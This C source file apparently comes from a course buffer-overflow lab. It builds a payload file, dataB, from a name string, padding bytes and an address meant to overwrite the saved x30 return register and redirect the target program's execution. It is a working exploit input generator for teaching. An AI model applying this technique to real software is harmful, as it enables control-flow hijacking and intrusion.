/*--------------------------------------------------------------------*/
/* createdataB.c                                                      */
/* Author: Vincent Liu, Rashmiya Hasan                                */
/*--------------------------------------------------------------------*/

#include <stdio.h>

int main() {
    FILE* psFile;
    unsigned long targetAddr = 0x400890;
    int buffer;

    psFile = fopen("dataB", "w");

    char name[] = "Vincent and Rashmiya";
    fwrite(&name, sizeof(char), sizeof name, psFile);

    for (buffer = 21; buffer < 48; buffer++) {
        fputc('B', psFile);
    }

    /*writes the new x30 address into the 48th byte*/
    fwrite(&targetAddr, sizeof(unsigned long), 1, psFile);

    fputc('\n', psFile);
    fclose(psFile);

    return 0;

}